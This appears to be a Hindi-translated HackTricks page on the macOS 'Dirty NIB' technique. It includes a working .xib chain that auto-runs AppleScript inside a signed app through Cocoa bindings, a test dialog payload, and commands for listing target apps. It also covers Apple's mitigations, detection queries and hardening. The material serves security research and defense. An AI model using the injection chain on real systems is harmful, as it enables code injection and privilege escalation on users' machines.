# <span class="translation-source-anchor" id="macos-dirty-nib"></span>macOS डर्टी NIB

{{#include ../../../banners/hacktricks-training.md}}

डर्टी NIB का अर्थ है हस्ताक्षरित macOS ऐप बंडल के अंदर Interface Builder फ़ाइलों (.xib/.nib) का दुरुपयोग करके लक्ष्य प्रक्रिया के भीतर हमलावर-नियंत्रित लॉजिक चलाना, जिससे उस प्रक्रिया के entitlements और TCC अनुमतियाँ विरासत में मिल जाती हैं। इस तकनीक का मूल दस्तावेज़ीकरण xpn (MDSec) ने किया था और बाद में Sector7 ने इसे सामान्यीकृत करके काफ़ी विस्तार दिया, जिन्होंने macOS 13 Ventura और macOS 14 Sonoma में Apple के सुरक्षा उपायों को भी शामिल किया।<sup>[[1]](#references)[[2]](#references)</sup> पृष्ठभूमि और विस्तृत विश्लेषण के लिए, अंत में दिए गए संदर्भ देखें।

> संक्षेप में
> • macOS 13 Ventura से पहले: किसी बंडल की MainMenu.nib (या स्टार्टअप पर लोड होने वाली किसी अन्य nib) को बदलने से प्रक्रिया में कोड इंजेक्शन भरोसेमंद तरीके से किया जा सकता था और अक्सर विशेषाधिकार भी बढ़ाए जा सकते थे।  
> • macOS 13 (Ventura) से, और macOS 14 (Sonoma) में हुए सुधारों के बाद: पहली बार लॉन्च पर गहन सत्यापन, बंडल सुरक्षा, Launch Constraints और नई TCC “App Management” अनुमति, असंबंधित ऐप्स द्वारा लॉन्च के बाद nib में छेड़छाड़ को काफ़ी हद तक रोकते हैं। कुछ विशिष्ट परिस्थितियों में हमले अब भी संभव हो सकते हैं (जैसे, अपने ऐप्स में बदलाव करने वाले उसी डेवलपर के टूल, या उपयोगकर्ता द्वारा App Management/Full Disk Access की अनुमति दिए गए टर्मिनल)।

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>NIB/XIB फ़ाइलें क्या हैं

Nib (NeXT Interface Builder का संक्षिप्त रूप) फ़ाइलें क्रमबद्ध UI ऑब्जेक्ट ग्राफ़ होती हैं, जिनका उपयोग AppKit ऐप्स करते हैं। आधुनिक Xcode संपादन योग्य XML .xib फ़ाइलें संग्रहीत करता है, जिन्हें बिल्ड के समय .nib में संकलित किया जाता है। एक सामान्य ऐप अपना मुख्य UI `NSApplicationMain()` के ज़रिए लोड करता है, जो ऐप की Info.plist से `NSMainNibFile` कुंजी पढ़ता है और रनटाइम पर ऑब्जेक्ट ग्राफ़ को इंस्टैंशिएट करता है।

हमले को संभव बनाने वाले मुख्य बिंदु:
- NIB लोडिंग किसी भी Objective‑C क्लास को इंस्टैंशिएट कर सकती है, इसके लिए NSSecureCoding के अनुरूप होना आवश्यक नहीं है (Apple का nib loader, `initWithCoder:` उपलब्ध न होने पर `init`/`initWithFrame:` पर निर्भर करता है)।
- Cocoa Bindings का दुरुपयोग करके nib इंस्टैंशिएट होते समय मेथड कॉल किए जा सकते हैं, जिनमें ऐसी क्रमिक कॉल भी शामिल हैं जिनके लिए उपयोगकर्ता की कोई सहभागिता आवश्यक नहीं होती।


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>डर्टी NIB इंजेक्शन प्रक्रिया (हमलावर का दृष्टिकोण)

Ventura से पहले की पारंपरिक प्रक्रिया:
1) एक दुर्भावनापूर्ण .xib बनाएँ
- एक `NSAppleScript` ऑब्जेक्ट (या अन्य “गैजेट” क्लास, जैसे `NSTask`) जोड़ें।
- एक `NSTextField` जोड़ें, जिसके शीर्षक में पेलोड हो (जैसे, AppleScript या कमांड के आर्ग्युमेंट)।
- एक या अधिक `NSMenuItem` ऑब्जेक्ट जोड़ें, जिन्हें बाइंडिंग के ज़रिए लक्ष्य ऑब्जेक्ट के मेथड कॉल करने के लिए जोड़ा गया हो।

2) उपयोगकर्ता के क्लिक के बिना अपने-आप ट्रिगर करें
- बाइंडिंग का उपयोग करके मेनू आइटम का target/selector सेट करें और फिर निजी `_corePerformAction` मेथड को कॉल करें, ताकि nib लोड होते ही कार्रवाई अपने-आप शुरू हो जाए। इससे उपयोगकर्ता को बटन क्लिक करने की ज़रूरत नहीं रहती।

.xib के भीतर स्वतः-ट्रिगर होने वाली शृंखला का एक न्यूनतम उदाहरण (स्पष्टता के लिए संक्षिप्त):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
इससे nib लोड होते ही लक्ष्य प्रक्रिया में मनमाना AppleScript निष्पादित किया जा सकता है।<sup>[[1]](#references)</sup> उन्नत शृंखलाएँ:
- मनमानी AppKit क्लास (जैसे, `NSTask`) इंस्टैंशिएट करें और `-launch` जैसी शून्य-आर्ग्युमेंट वाली विधियाँ कॉल करें।
- ऊपर बताई गई बाइंडिंग युक्ति के ज़रिए ऑब्जेक्ट आर्ग्युमेंट के साथ मनमाने सिलेक्टर कॉल करें।
- Objective‑C से ब्रिज करने और चुने हुए C API कॉल करने के लिए AppleScriptObjC.framework लोड करें।
- उन पुराने सिस्टम पर जिनमें Python.framework अब भी शामिल है, Python से ब्रिज करें और फिर मनमाने C फ़ंक्शन कॉल करने के लिए `ctypes` का इस्तेमाल करें (Sector7 का शोध)।<sup>[[2]](#references)</sup>

3) ऐप की nib बदलें
- target.app को किसी लिखने योग्य स्थान पर कॉपी करें, उदाहरण के लिए `Contents/Resources/MainMenu.nib` को दुर्भावनापूर्ण nib से बदलें और target.app चलाएँ। Ventura से पहले, Gatekeeper का एक बार आकलन हो जाने के बाद, आगे के लॉन्च में केवल सतही हस्ताक्षर जाँच होती थी, इसलिए गैर-निष्पादन योग्य संसाधनों (जैसे .nib) की दोबारा पुष्टि नहीं की जाती थी।

दृश्यमान परीक्षण के लिए AppleScript पेलोड का उदाहरण:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>आधुनिक macOS सुरक्षा उपाय (Ventura/Monterey/Sonoma/Sequoia)

Apple ने कई व्यापक शमन उपाय लागू किए हैं, जो आधुनिक macOS में Dirty NIB की व्यवहार्यता को काफ़ी कम करते हैं:<sup>[[2]](#references)</sup>
- पहले लॉन्च पर गहन सत्यापन और बंडल सुरक्षा (macOS 13 Ventura)
  - किसी भी ऐप को पहली बार चलाने पर (क्वारंटीन किया गया हो या नहीं), गहन हस्ताक्षर जाँच बंडल के सभी संसाधनों को कवर करती है। इसके बाद बंडल सुरक्षित हो जाता है: केवल उसी डेवलपर के ऐप (या ऐप द्वारा स्पष्ट रूप से अनुमति प्राप्त ऐप) ही उसकी सामग्री में बदलाव कर सकते हैं। किसी अन्य ऐप को दूसरे ऐप के बंडल में लिखने के लिए नई TCC “ऐप प्रबंधन” अनुमति चाहिए।
- लॉन्च प्रतिबंध (macOS 13 Ventura)
  - सिस्टम/Apple के साथ बंडल किए गए ऐप को कहीं और कॉपी करके चलाया नहीं जा सकता; इससे OS ऐप के लिए “/tmp में कॉपी करें, पैच करें, चलाएँ” वाला तरीका निष्प्रभावी हो जाता है।
- macOS 14 Sonoma में सुधार
  - Apple ने App Management को और सख़्त किया और Sector7 द्वारा बताए गए ज्ञात बायपास (जैसे, CVE‑2023‑40450) ठीक किए। Python.framework को इससे पहले (macOS 12.3 में) हटा दिया गया था, जिससे कुछ विशेषाधिकार-वृद्धि की शृंखलाएँ टूट गईं।
- Gatekeeper/Quarantine में बदलाव
  - इस तकनीक को प्रभावित करने वाले Gatekeeper, प्रोवेनेंस और आकलन संबंधी बदलावों की विस्तृत चर्चा के लिए नीचे संदर्भित पृष्ठ देखें।

> व्यावहारिक निहितार्थ
> • Ventura+ पर, आम तौर पर आप किसी तृतीय-पक्ष ऐप की .nib फ़ाइल में बदलाव नहीं कर सकते, जब तक आपकी प्रक्रिया के पास App Management अनुमति न हो या वह लक्ष्य वाले ऐप के समान Team ID से हस्ताक्षरित न हो (जैसे, डेवलपर टूलिंग)।  
> • शेल/टर्मिनल को App Management या Full Disk Access देने से यह आक्रमण सतह प्रभावी रूप से फिर खुल जाती है—उस टर्मिनल के संदर्भ में कोड निष्पादित कर सकने वाली किसी भी चीज़ के लिए।


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>लॉन्च प्रतिबंधों से निपटना

Ventura से शुरू होकर, लॉन्च प्रतिबंध कई Apple ऐप को उनके डिफ़ॉल्ट स्थान के अलावा अन्य स्थानों से चलने से रोकते हैं। यदि आप Ventura-पूर्व के उन वर्कफ़्लो पर निर्भर थे—जैसे, किसी Apple ऐप को अस्थायी डायरेक्टरी में कॉपी करना, `MainMenu.nib` में बदलाव करना और उसे लॉन्च करना—तो >= 13.0 पर इसके विफल होने की अपेक्षा करें।


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>लक्ष्यों और nib की सूची बनाना (शोध/पुराने सिस्टम के लिए उपयोगी)

- ऐसे ऐप्स खोजें जिनका UI nib-आधारित हो:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- बंडल के भीतर संभावित nib संसाधन खोजें:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- कोड हस्ताक्षरों का गहराई से सत्यापन करें (यदि आपने संसाधनों में छेड़छाड़ की है और दोबारा हस्ताक्षर नहीं किए हैं, तो यह विफल होगा):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> ध्यान दें: आधुनिक macOS पर, उचित प्राधिकरण के बिना किसी अन्य ऐप के बंडल में लिखने का प्रयास करने पर बंडल सुरक्षा/TCC आपको रोक देगा।


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>पहचान और DFIR के सुझाव

- बंडल संसाधनों की फ़ाइल अखंडता निगरानी
  - इंस्टॉल किए गए ऐप्स में `Contents/Resources/*.nib` और अन्य गैर-एक्ज़ीक्यूटेबल संसाधनों के mtime/ctime में बदलावों पर नज़र रखें।
- यूनिफ़ाइड लॉग और प्रक्रिया का व्यवहार
  - GUI ऐप्स के भीतर अप्रत्याशित AppleScript निष्पादन और AppleScriptObjC या Python.framework लोड करने वाली प्रक्रियाओं पर नज़र रखें। उदाहरण:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- सक्रिय आकलन
  - यह सुनिश्चित करने के लिए कि संसाधन बरकरार हैं, महत्वपूर्ण ऐप्स पर समय-समय पर `codesign --verify --deep` चलाएँ।
- विशेषाधिकार संदर्भ
  - ऑडिट करें कि किन उपयोगकर्ताओं/प्रक्रियाओं के पास TCC “ऐप प्रबंधन” या पूर्ण डिस्क एक्सेस है (विशेषकर टर्मिनल और प्रबंधन एजेंट)। सामान्य-उद्देश्य वाले शेल से ये अनुमतियाँ हटाने पर Dirty NIB-शैली की छेड़छाड़ को फिर से सक्षम करना आसान नहीं रहेगा।


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>रक्षात्मक सुरक्षा-सुदृढ़ीकरण (डेवलपर और सुरक्षा रक्षक)

- प्रोग्रामैटिक UI को प्राथमिकता दें या nibs से इंस्टैंशिएट होने वाली चीज़ों को सीमित करें। nib ग्राफ़ में शक्तिशाली क्लास (जैसे, `NSTask`) शामिल करने से बचें और ऐसी बाइंडिंग से भी बचें जो अप्रत्यक्ष रूप से मनमाने ऑब्जेक्ट पर सिलेक्टर लागू करती हों।
- Library Validation के साथ hardened runtime अपनाएँ (यह आधुनिक ऐप्स के लिए पहले से ही मानक है)। हालाँकि इससे nib इंजेक्शन अपने आप नहीं रुकता, लेकिन यह आसानी से नेटिव कोड लोड करने से रोकता है और हमलावरों को केवल स्क्रिप्टिंग पेलोड तक सीमित करता है।
- सामान्य-उद्देश्य वाले टूल में व्यापक ऐप प्रबंधन अनुमतियों का अनुरोध न करें और न ही उन पर निर्भर रहें। यदि MDM के लिए ऐप प्रबंधन आवश्यक है, तो उस संदर्भ को उपयोगकर्ता-चालित शेल से अलग रखें।
- अपने ऐप बंडल की अखंडता का नियमित रूप से सत्यापन करें और अपने अपडेट तंत्र को बंडल संसाधनों को स्वयं ठीक करने योग्य बनाएँ।


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>HackTricks में संबंधित लेख

इस तकनीक को प्रभावित करने वाले Gatekeeper, क्वारंटीन और प्रोवेनेंस में बदलावों के बारे में अधिक जानें:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [xpn – DirtyNIB (Pages उदाहरण सहित मूल लेख)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – प्रोसेस इंजेक्शन को दृश्य बनाना: nib फ़ाइलों का उपयोग करके सभी macOS ऐप्स का शोषण (5 अप्रैल, 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
